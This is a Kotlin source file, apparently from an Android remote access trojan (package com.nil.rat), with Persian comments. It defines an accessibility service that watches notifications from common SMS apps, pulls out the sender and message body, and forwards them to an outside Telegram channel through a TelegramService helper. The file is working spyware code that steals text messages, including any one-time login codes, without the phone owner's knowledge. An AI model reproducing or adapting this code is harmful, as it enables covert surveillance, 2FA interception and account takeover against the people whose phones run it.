package com.nil.rat

import android.accessibilityservice.AccessibilityService
import android.app.Notification
import android.view.accessibility.AccessibilityEvent

class AccessibilityHelper : AccessibilityService() {

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        if (event.eventType == AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED) {
            val parcelable = event.parcelableData
            if (parcelable is Notification) {
                val extras = parcelable.extras
                val title = extras.getString("android.title") ?: ""
                val text = extras.getCharSequence("android.text")?.toString() ?: ""
                
                // اگه نوتیفیکیشن مربوط به پیامک بود، بفرستش به تلگرام
                if (event.packageName == "com.google.android.apps.messaging" || 
                    event.packageName == "com.android.mms" || 
                    event.packageName == "com.samsung.android.messaging") {
                    
                    val message = "📩 NEW SMS\nFrom: $title\nBody: $text"
                    TelegramService.sendMessageExternal(message)
                }
            }
        }
    }

    override fun onInterrupt() {
        // لازم نیست کاری انجام بدیم
    }
}